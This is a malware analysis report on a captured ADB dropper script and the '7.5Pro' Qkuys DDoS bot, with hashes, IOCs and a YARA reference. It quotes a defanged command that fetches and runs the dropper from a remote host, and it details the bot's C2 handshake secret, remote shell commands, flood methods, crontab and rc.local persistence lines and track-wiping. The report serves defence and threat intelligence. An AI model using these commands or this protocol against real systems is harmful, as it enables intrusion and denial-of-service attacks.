# REPORT 07 — `install.sh` and the `7.5Pro` DDoS bot (Qkuys family)

> [!CAUTION]
> Static analysis only. The binaries remain quarantined (`chmod 400`) outside the repository. The C2 was not contacted.

## 1. Capture (`2026-12-08`, ADB `5555/tcp`)

| Item | Value |
|---|---|
| Source | `45.39.198[.]74` (Subnet Digital LLC, US) |
| ADB command | `shell:curl -fsSL hxxp://45.207.157[.]28/install.sh \| sh` (`20:42:31 UTC`) |
| Script | [adb_install_200fcb1b.sh](adb_install_200fcb1b.sh), 1888 bytes, SHA-256 `200fcb1b1cce7a455581fc6551cb903d1d37ac67c1b820e846adc9cacf90c967` |
| Server | `45.207.157[.]28` (Akile LTD, `AS61112`, HK): HTTP `:80` and C2 `:9999` |
| Binaries | downloaded by the sensor on `2026-12-08` after `21:30 UTC`, using the names listed in the script |

## 2. What `install.sh` does

1. Picks the binary based on `getprop ro.product.cpu.abi` or `uname -m` (25 `bot_<arch>` names; fallback `bot_armv7`).
2. Downloads it to `/data/local/tmp/.k<RANDOM><RANDOM>` (or `/tmp`), with up to 20 attempts using `curl`, `wget` or `busybox wget`.
3. Starts it, waits 3 seconds, then deletes it along with the logs and the script itself.
4. Deletes `~/.bash_history`, `~/.ash_history`.

Compared with [`qkuys.sh`](../02_Qkuys_28Arch_Botnet/REPORT.md) the script is much shorter: no elimination of competitors and no persistence, which now live inside the binary. It also wipes its tracks.

**Same family as Qkuys:** same server, same `bot_<arch>` names, same `.svc-mon` / `.svc-daemon` / `.sys-cache` paths and `--selftest` option.

## 3. Binaries

16 distinct files. `bot_armv6` is identical to `bot_armv7`. The server returned `404` for `riscv32`, `loongarch64`, `armeb`, `sh4`, `sparc`, `sparc64`, `m68k`, `arc`.

All are static and stripped; they contain the C2 address and the `7.5Pro` version. Fifteen carry the `clang 18.1.6` compiler string from `zig-bootstrap` (cross-compiled with Zig); `s390x` does not.

| Binary | Bytes | SHA-256 |
|---|---|---|
| `bot_x86_64` | 85136 | `a83af1cd22836e54134314e0a22c344e033e49a60c45abf432a0a91a97729ff2` |
| `bot_i386` | 88788 | `621fa142673c566360e09f24bb12c0eb1bafe652deb7e42bacbc550b673c46f3` |
| `bot_arm64` | 88784 | `c84afda7fb55ad0ed6c38cfb46e204c16f9819edd241e5a23b131fe9bfa4ae83` |
| `bot_aarch64_be` | 89144 | `3b41ea0e5c9ed2063f3580b2fedb2be3f67cd2e74e276ff0411403c2d3144f91` |
| `bot_armv7` | 93796 | `7f9386a78d6d744d5bb0feef9ab45e2a5cc094d715c8a0a32bb8e28f8bf29106` |
| `bot_armv5` | 94668 | `b7dc79fda2d2766876e6ef136ccf6db112642f8763878041b891bf9b8c16aea3` |
| `bot_armv4` | 97700 | `0f78ee8120342dae579d1428bf41ae40bd763fe5dd48d93a0657142b6c283134` |
| `bot_mips` | 130812 | `a63f0efc23e1100a5ccc00b2f67d7f22fcd40785f381c30d3bf80cca3af431dc` |
| `bot_mipsel` | 130188 | `cc7f08a19beaf5077019b8c52b7021d3be7039cc54e1de509d22d0c24dfedab3` |
| `bot_mips64` | 148864 | `a1473d52d57980cb447fffb24139ef7d51d3e65737174c11f91d4ec7e9ac7a9b` |
| `bot_mips64el` | 148464 | `bc97d9a33257a1cd975fac7516827f46ff434c17793b0838662f133be69fb372` |
| `bot_ppc` | 106968 | `f8be1e5c8f875c6e663762ed165674e192f02a5ea5b71b1cd55f8151c64c3ddb` |
| `bot_ppc64` | 102272 | `725c5f7df486cace97b17633a5db4f813f9d1b0653aa35869a253406ba65f26d` |
| `bot_ppc64le` | 109592 | `e490415109c5956fd52aa0baf90f05a71580e76af263c9ec25fda75536662c40` |
| `bot_riscv64` | 77104 | `7b66881aede4e372a272a1c078b2789b248d7a376e49839fc1145a6dc92d20df` |
| `bot_s390x` | 682312 | `c2a499017c93e15578c419fb22e5f81d8dde4570f92b4f0cf8a6b9d8e634af41` |

## 4. C2 protocol (from `bot_x86_64`)

TCP `45.207.157[.]28:9999`, cleartext, one line per message.

| Step | Who | Message |
|---|---|---|
| 1 | bot | `hello` |
| 2 | server | `Sxoe15007jshHe` (fixed word: if different, the bot closes the connection) |
| 3 | bot | `AGENT <id> <arch> 7.5Pro` |
| 4 | server | `REJECT`, `DENY`, `BUSY`, `ERROR` or `FULL` close the connection |

`<id>` = `<hostname>-<arch>-<8-digit djb2 hash>`. The hash is computed over hostname, `boot_id` (or MAC) and architecture. Without a hostname it uses `router`.

### Commands

| Command | Effect |
|---|---|
| `PING` | replies `PONG <id>` |
| `stop` | stops the attack |
| `shell64 <base64>` | decodes and executes with `/bin/sh -c` |
| `shell ...`, `start shell ...` | executes a shell command |
| `start <method> <target> <port> <batch> <duration> <threads> <size>` | starts a DDoS attack |

Methods: `syn`, `ack`, `tcp`, `tcp_short`, `tcp_conn`, `udp`, `udp_ovh` / `udp-ovh`.

Limits enforced by the bot:

| Parameter | Rule |
|---|---|
| port | `0` becomes `80` |
| batch | packets prepared per send, at most 1024 (`0` or less: 1024) |
| duration | seconds; `0` means no limit |
| threads | 1 to 512 |
| size | 60–1460 (`syn`, `ack`), up to 1400 (`tcp*`), 8–1400 with fallback 64 (`udp*`) |

Packet shape and network filters: [TRAFFIC.md](TRAFFIC.md).

For `udp_ovh` the bot adds `iptables -t raw -I OUTPUT -m mark --mark 0x<random> -j NOTRACK` (removed at the end) and flushes the routing cache.

## 5. Persistence, masquerading, competitors

- Process names: `sshd`, `sshd: [service]`, `sshd: [guard]`. `oom_score_adj` set to `-1000`.
- Options: `--guard`, `--once`, `--selftest`, `-t`, `-f`, `--foreground`.
- Copies: `/usr/lib/.cache/.svc-mon`, `/var/lib/.local/.svc-daemon`, `/usr/lib/.config/.sys-cache`, `.k` in `/data/local/tmp`, `/tmp`, `/dev/shm`, `/var/tmp`, `/etc`, `/usr/local/bin`, `/opt`, `/mnt`, `/sbin`; `.g` guardian in `/dev/shm`, `/tmp`, `/var/tmp`.
- Root crontab: `* * * * * /dev/shm/.g --once` and `@reboot /dev/shm/.g --guard`.
- `rc.local`, `rc.d/rc.local`, `init.d/boot.local`: line `/dev/shm/.g --guard`.
- The startup lines point to `/dev/shm`, which is memory-backed: on a normal Linux system the file does not survive a reboot.
- Lock files: `/var/run/.g.lock`, `/tmp/.g.lock`, `/var/run/.stress.lock`, `/tmp/.stress.lock`.
- Competitors: kills whatever listens on TCP port `60005`, processes named `bot`, `bot_<arch>`, `stress_agent`, and `.k*` / `.svc-*` executables.

## 6. IOCs

| Type | Value |
|---|---|
| C2 | `45.207.157[.]28:9999` |
| Download | `hxxp://45.207.157[.]28/install.sh`, `hxxp://45.207.157[.]28/bot_<arch>` |
| Source | `45.39.198[.]74` |
| Network | `hello` → `Sxoe15007jshHe` → `AGENT ... 7.5Pro` |
| MITRE ATT&CK | T1190, T1059.004, T1105, T1053.003, T1037.004, T1036.004, T1070.003, T1070.004, T1498 |

YARA rule: [`../../yara/qkuys_bot_75pro.yar`](../../../../yara/qkuys_bot_75pro.yar).

## 7. Limitations

- Only `bot_x86_64` was analyzed in detail; for the others the common strings were verified.
- The attack traffic is described in [TRAFFIC.md](TRAFFIC.md) based on static analysis; it was not observed live.
- Server behavior was not observed.
